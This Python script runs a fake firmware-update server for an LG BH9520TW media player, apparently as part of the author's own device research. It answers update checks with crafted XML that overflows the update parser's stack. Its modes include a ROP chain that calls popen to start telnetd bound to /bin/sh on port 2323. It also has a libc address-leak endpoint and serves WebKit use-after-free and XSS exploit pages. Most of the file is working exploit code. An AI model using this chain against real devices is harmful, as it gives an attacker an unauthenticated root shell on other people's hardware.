#!/usr/bin/env python3
"""
Trigger controlado para o parser netupt do BH9520TW.

Modos (FAKE_MODE):
  safe    -> RESULT_CD=900, UPDATE_CNT=0, IMAGE_SIZE=0 (sem update; o parser sai antes de ler IMAGE_SIZE)
  exploit -> RESULT_CD=900, UPDATE_CNT=1, IMAGE_SIZE=39 x 'A' (crash 0x00414141)

Nao serve ROM. Qualquer GET retorna 404. Escuta em 0.0.0.0:18081.
Use o REDIRECT de 80 -> 18081 apenas para o IP do aparelho.
"""
import base64
import html
import http.server
import os
import re
import socketserver
import struct
import time
import urllib.parse

PORT = int(os.environ.get("FAKE_CDN_PORT", "18081"))
MODE = os.environ.get("FAKE_MODE", "safe").strip().lower()
BROWSER_MODE = os.environ.get("FAKE_BROWSER", "test").strip().lower()
EXPLOIT_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "browser_exploit_15423.html")
CONTROL_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "browser_control_15423.html")
LIGHT_CONTROL_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "browser_light_control_15423.html")
LIGHT_UAF_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "browser_light_uaf_15423.html")
FILETEST_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "browser_filetest.html")
USB_REDIRECT_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "browser_usb_redirect.html")
PLAYER_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "browser_player.html")
PLAYER_DIRECT_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "browser_player_direct.html")
MP3_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "silence.mp3")
SCA7_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "sca7")
ROP_RESPONSE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "rop_be_response.xml")
ROP_STACK_RESPONSE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "rop_stack_response.xml")
SCA7_MODE = os.environ.get("FAKE_SCA7", "benign").strip().lower()
FAKE_DELAY = float(os.environ.get("FAKE_DELAY", "0") or "0")
BBASE = "/tmp/b_base.txt"
REQ_ID_FALLBACK = "00000000031542094285"
EXPLOIT_SIZE = "A" * 39  # 36 bytes ate o LR + 3 bytes do endereco 0x00414141
# 35 x 'A' + U+00B1 (C2 B1) + 'A' + ' ' = 39 bytes UTF-8.
# Os 3 bytes finais (B1 41 20) viram LR=0x002041B1; em 0x2041B0 ha `udf #0xcd`.
UDF_PAYLOAD = "A" * 35 + "\u00b1" + "A "
# Build B (2.75 MB, o que roda a UI de update): buffer em r7+0x14, LR salvo
# em r7+0x34 -> offset 32. 35 bytes: 32 x 'A' + 3 bytes do LR (3d 42 09).
# LR=0x0009423D -> 0x9423C: udf #0xc5 (SIGILL deterministico).
B_UDF_PAYLOAD = "A" * 40 + "=B\t"

XML_TMPL = (
    '<?xml version="1.0" encoding="utf-8"?>'
    '<RESPONSE>'
    '<REQ_ID>{req_id}</REQ_ID>'
    '<RESULT_CD>{result_cd}</RESULT_CD>'
    '<MSG>{msg}</MSG>'
    '<IMAGE_URL>{image_url}</IMAGE_URL>'
    '<UPDATE_CNT>{update_cnt}</UPDATE_CNT>'
    '<IMAGE_SIZE>{image_size}</IMAGE_SIZE>'
    '<IMAGE_DIR>{image_dir}</IMAGE_DIR>'
    '<IMAGE_NAME>{image_name}</IMAGE_NAME>'
    '<IMAGE_REV>{image_rev}</IMAGE_REV>'
    '<IMAGE_VER>{image_ver}</IMAGE_VER>'
    '<CDN_URL>{cdn_url}</CDN_URL>'
    '</RESPONSE>'
)


def extract_req_id(body: bytes) -> str:
    # O request real nao tem REQ_ID; o servidor real devolve um id fixo.
    try:
        raw = base64.b64decode(body, validate=False)
        text = raw.decode("utf-8", "replace")
        start = text.find("<REQ_ID>")
        end = text.find("</REQ_ID>", start)
        if start != -1 and end != -1:
            val = text[start + len("<REQ_ID>"):end].strip()
            if val:
                return val
    except Exception:
        pass
    return REQ_ID_FALLBACK


def fe_safe_xml(req_id: str) -> str:
    # Resposta FE "latest": fecha o check sem deixar a UI presa em checking.
    params = dict(
        result_cd="900",
        msg="Current version is the latest",
        image_url="http://acdnus.lge.com/servlet/CdnCheckFEInfoCmd.cfec",
        update_cnt="0",
        image_size="0",
        image_dir="",
        image_name="",
        image_rev="",
        image_ver="",
        cdn_url="",
    )
    return XML_TMPL.format(req_id=req_id, **params)


def popen_xml_for_base(base: int):
    POP5=base+0x67c44; STORE=base+0x67c40; ZERO=base+0xd9d78; CALL=base+0x1984c
    POPEN=base+0x5a734; MODE=base+0x5a270; BSS=base+0x129e30; FILL=0x41414141
    CMD="/usr/sbin/telnetd -l /bin/sh -p 2323 -F & #"
    CMD_PAD=CMD+" "*(44-len(CMD))
    words=[struct.unpack('<I',CMD_PAD[i:i+4].encode())[0] for i in range(0,44,4)]
    chain=[words[0],FILL,BSS-16,FILL,FILL,STORE]
    for i in range(1,11):
        chain += [words[i],FILL,BSS+4*i-16,FILL,FILL,STORE]
    chain += [FILL,FILL,BSS+len(CMD_PAD)-1,FILL,FILL,ZERO]
    chain += [FILL,FILL,FILL,CALL]
    chain += [FILL,FILL,FILL,FILL,POPEN,FILL,FILL,BSS,MODE,FILL]
    payload=b'A'*40+struct.pack('<I',POP5)+b''.join(struct.pack('<I',w) for w in chain)
    if not all(0x20<=b<=0x7e for b in payload):
        return None
    esc=html.escape(payload.decode('latin1'),quote=True)
    return ('<?xml version="1.0" encoding="utf-8"?>'
            f'<RESPONSE><REQ_ID>{REQ_ID_FALLBACK}</REQ_ID><RESULT_CD>900</RESULT_CD><MSG>u</MSG>'
            '<IMAGE_URL>http://x/</IMAGE_URL><UPDATE_CNT>1</UPDATE_CNT>'
            f'<IMAGE_SIZE>{esc}</IMAGE_SIZE><IMAGE_DIR>x</IMAGE_DIR><IMAGE_NAME>x</IMAGE_NAME>'
            '<IMAGE_REV>1</IMAGE_REV><IMAGE_VER>1</IMAGE_VER>'
            '<CDN_URL>http://192.0.2.10:18081/</CDN_URL></RESPONSE>')

def response_xml(req_id: str) -> str:
    if MODE == "rop":
        with open(ROP_RESPONSE, "r", encoding="utf-8") as f:
            return f.read()
    if MODE == "rop_stack":
        with open(ROP_STACK_RESPONSE, "r", encoding="utf-8") as f:
            return f.read()
    if MODE in ("exploit", "udf", "budf"):
        if MODE == "exploit":
            payload = EXPLOIT_SIZE
        elif MODE == "udf":
            payload = UDF_PAYLOAD
        else:
            payload = B_UDF_PAYLOAD
        params = dict(
            result_cd="900",
            msg="Update available",
            image_url="http://127.0.0.1:1/x",
            update_cnt="1",
            image_size=payload,
            image_dir="/",
            image_name="x",
            image_rev="01",
            image_ver="BD9.748.01.00.C",
            cdn_url="http://127.0.0.1:1/",
        )
    else:
        params = dict(
            result_cd="900",
            msg="Current version is the latest",
            image_url="http://acdnus.lge.com/servlet/CdnCheckBEInfoCmd.cbec",
            update_cnt="0",
            image_size="0",
            image_dir="",
            image_name="",
            image_rev="",
            image_ver="",
            cdn_url="",
        )
    return XML_TMPL.format(req_id=req_id, **params)


def sca7_response(path):
    name = None
    if "authentication.xml" in path:
        name = "authentication.xml"
    elif "home.xml" in path:
        name = "home.xml"
    elif "packageList.xml" in path:
        name = "packageList.xml"
    elif "serviceList.xml" in path:
        name = "serviceList.xml"
    elif "app/use.xml" in path:
        name = "use.xml"
    if name:
        if SCA7_MODE == "bad":
            bad = os.path.join(SCA7_DIR, name.replace(".xml", "_bad.xml"))
            if os.path.exists(bad):
                return open(bad, "rb").read(), os.path.basename(bad)
        p = os.path.join(SCA7_DIR, name)
        if os.path.exists(p):
            return open(p, "rb").read(), name
    return None


class Handler(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        line = "%s %s\n" % (time.strftime("%Y-%m-%d %H:%M:%S"), fmt % args)
        with open("/tmp/fake_cdn_trigger.log", "a") as f:
            f.write(line)

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0) or 0)
        body = self.rfile.read(length)
        if self.path.startswith("/rest/appstore/") or self.path.startswith("/rest/sdp/"):
            r = sca7_response(self.path)
            if r is not None:
                data, label = r
                self.log_message("POST %s from %s Host=%s UA=%s -> sca7 %s", self.path, self.client_address[0], self.headers.get("Host", ""), self.headers.get("User-Agent", ""), label)
                self.send_response(200)
                self.send_header("Content-Type", "application/xml;charset=UTF-8")
                self.send_header("Cache-Control", "no-store")
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)
                self.close_connection = True
                return
        req_id = extract_req_id(body)
        if "CdnCheckBEInfoCmd.cbec" in self.path:
            endpoint = "BE"
            xml = None
            if FAKE_DELAY > 0:
                try: os.remove(BBASE)
                except OSError: pass
                deadline = time.time() + FAKE_DELAY
                base = None
                while time.time() < deadline:
                    if os.path.exists(BBASE):
                        try: base = open(BBASE).read().strip()
                        except OSError: base = None
                        break
                    time.sleep(0.1)
                if base:
                    try: xml = popen_xml_for_base(int(base, 16))
                    except Exception: xml = None
                    if xml: self.log_message("DYNAMIC base=%s", base)
            if xml is None:
                xml = response_xml(req_id)
        elif "CdnCheckFEInfoCmd.cfec" in self.path:
            endpoint = "FE-safe"
            xml = fe_safe_xml(req_id)
        else:
            # POST de download do netupt (CDN_URL). Responde rapido para o
            # c_http_cmd_post_method retornar e a ROP executar.
            self.log_message("POST %s from %s len=%d unknown -> 200 empty", self.path, self.client_address[0], length)
            data = b"<RESPONSE><RESULT_CD>900</RESULT_CD><MSG>OK</MSG></RESPONSE>"
            self.send_response(200)
            self.send_header("Content-Type", "text/xml; charset=utf-8")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
            self.close_connection = True
            return
        resp = base64.b64encode(xml.encode("utf-8"))
        self.log_message(
            "POST %s from %s len=%d endpoint=%s mode=%s req_id=%s size=%d",
            self.path, self.client_address[0], length, endpoint, MODE, req_id, len(xml),
        )
        self.send_response(200)
        self.send_header("Content-Type", "text/html;charset=UTF-8")
        self.send_header("Content-Length", str(len(resp)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(resp)
        self.close_connection = True

    def do_GET(self):
        host = self.headers.get("Host", "")
        if self.path.startswith("/a.mp3"):
            data = open(MP3_FILE, "rb").read() if os.path.exists(MP3_FILE) else b""
            self.log_message("GET /a.mp3 from %s Host=%s Range=%s UA=%s -> %d bytes", self.client_address[0], host, self.headers.get("Range",""), self.headers.get("User-Agent",""), len(data))
            self.send_response(200)
            self.send_header("Content-Type", "audio/mpeg")
            self.send_header("Accept-Ranges", "bytes")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
            self.close_connection = True
            return
        if self.path.startswith("/leak"):
            try:
                q = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
                t = (q.get("t") or [""])[0]
                d = (q.get("d") or [""])[0]
                if t.startswith("blibc_") and "libc-2.12.2.so" in d:
                    m = re.match(r"([0-9a-f]+)-", d)
                    if m:
                        open(BBASE, "w").write(m.group(1))
                        self.log_message("BBASE %s (%s)", m.group(1), t)
            except Exception:
                pass
            self.log_message("LEAK from %s Host=%s %s", self.client_address[0], host, self.path[:4000])
            gif = base64.b64decode("R0lGODlhAQABAIAAAAAAAP///ywAAAAAAQABAAACAUwAOw==")
            self.send_response(200)
            self.send_header("Content-Type", "image/gif")
            self.send_header("Content-Length", str(len(gif)))
            self.end_headers()
            self.wfile.write(gif)
            self.close_connection = True
            return
        if self.path.startswith("/lg78-ping"):
            gif = base64.b64decode("R0lGODlhAQABAIAAAAAAAP///ywAAAAAAQABAAACAUwAOw==")
            self.log_message("GET %s from %s Host=%s -> 1x1 gif (browser test)", self.path, self.client_address[0], host)
            self.send_response(200)
            self.send_header("Content-Type", "image/gif")
            self.send_header("Content-Length", str(len(gif)))
            self.end_headers()
            self.wfile.write(gif)
            self.close_connection = True
            return
        if self.path.startswith("/rest/sdp/") or self.path.startswith("/rest/appstore/"):
            r = sca7_response(self.path)
            if r is not None:
                data, label = r
                self.log_message("GET %s from %s Host=%s UA=%s -> sca7 %s", self.path, self.client_address[0], host, self.headers.get("User-Agent", ""), label)
                self.send_response(200)
                self.send_header("Content-Type", "application/xml;charset=UTF-8")
                self.send_header("Cache-Control", "no-store")
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)
                self.close_connection = True
                return
        if "_partners/lg_v2/index.html" in self.path:
            if BROWSER_MODE == "player_direct" and os.path.exists(PLAYER_DIRECT_FILE):
                page = open(PLAYER_DIRECT_FILE, "rb").read()
                label = "direct file:// player page with lg_media_url XSS"
            elif BROWSER_MODE == "player" and os.path.exists(PLAYER_FILE):
                page = open(PLAYER_FILE, "rb").read()
                label = "media plugin/player XSS page"
            elif BROWSER_MODE == "usb" and os.path.exists(USB_REDIRECT_FILE):
                page = open(USB_REDIRECT_FILE, "rb").read()
                label = "USB file:// redirect page"
            elif BROWSER_MODE == "filetest" and os.path.exists(FILETEST_FILE):
                page = open(FILETEST_FILE, "rb").read()
                label = "file:// reader test page"
            elif BROWSER_MODE == "exploit" and os.path.exists(EXPLOIT_FILE):
                page = open(EXPLOIT_FILE, "rb").read()
                label = "EDB-15423 CVE-2010-1807 exploit page"
            elif BROWSER_MODE == "control" and os.path.exists(CONTROL_FILE):
                page = open(CONTROL_FILE, "rb").read()
                label = "control page (heap writes, no parseFloat UAF)"
            elif BROWSER_MODE == "light_control" and os.path.exists(LIGHT_CONTROL_FILE):
                page = open(LIGHT_CONTROL_FILE, "rb").read()
                label = "light control page (heap array only, no DOM dump, no UAF)"
            elif BROWSER_MODE == "light_uaf" and os.path.exists(LIGHT_UAF_FILE):
                page = open(LIGHT_UAF_FILE, "rb").read()
                label = "light UAF page (heap array + parseFloat, no DOM dump)"
            else:
                page = (
                    "<!doctype html><html><head><meta charset='utf-8'>"
                    "<title>LG78 WebKit test</title></head>"
                    "<body style='margin:0;background:#000;color:#0f0;font-family:monospace'>"
                    "<h1>LG78 BROWSER TEST OK</h1>"
                    "<p>Se voce esta vendo isso, o browser buscou a pagina no servidor local.</p>"
                    "<p id='ua'></p>"
                    "<img src='/lg78-ping.gif' width='1' height='1' alt=''>"
                    "<script>document.getElementById('ua').textContent='UA: '+navigator.userAgent;</script>"
                    "</body></html>"
                ).encode("utf-8")
                label = "browser test page"
            ua = self.headers.get("User-Agent", "")
            self.log_message("GET %s from %s Host=%s UA=%s -> %s", self.path, self.client_address[0], host, ua, label)
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=UTF-8")
            self.send_header("Cache-Control", "no-store")
            self.send_header("Content-Length", str(len(page)))
            self.end_headers()
            self.wfile.write(page)
            self.close_connection = True
            return
        if self.path == "/favicon.ico":
            self.send_response(204)
            self.send_header("Content-Length", "0")
            self.end_headers()
            self.close_connection = True
            return
        # Nunca serve ROM/arquivo: elimina qualquer risco de flash.
        self.log_message("GET %s from %s Host=%s -> 404 (no firmware served)", self.path, self.client_address[0], host)
        self.send_response(404)
        self.send_header("Content-Length", "0")
        self.end_headers()
        self.close_connection = True


class Server(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


if __name__ == "__main__":
    print(f"trigger server on 0.0.0.0:{PORT}; mode={MODE}")
    with Server(("0.0.0.0", PORT), Handler) as httpd:
        httpd.serve_forever()
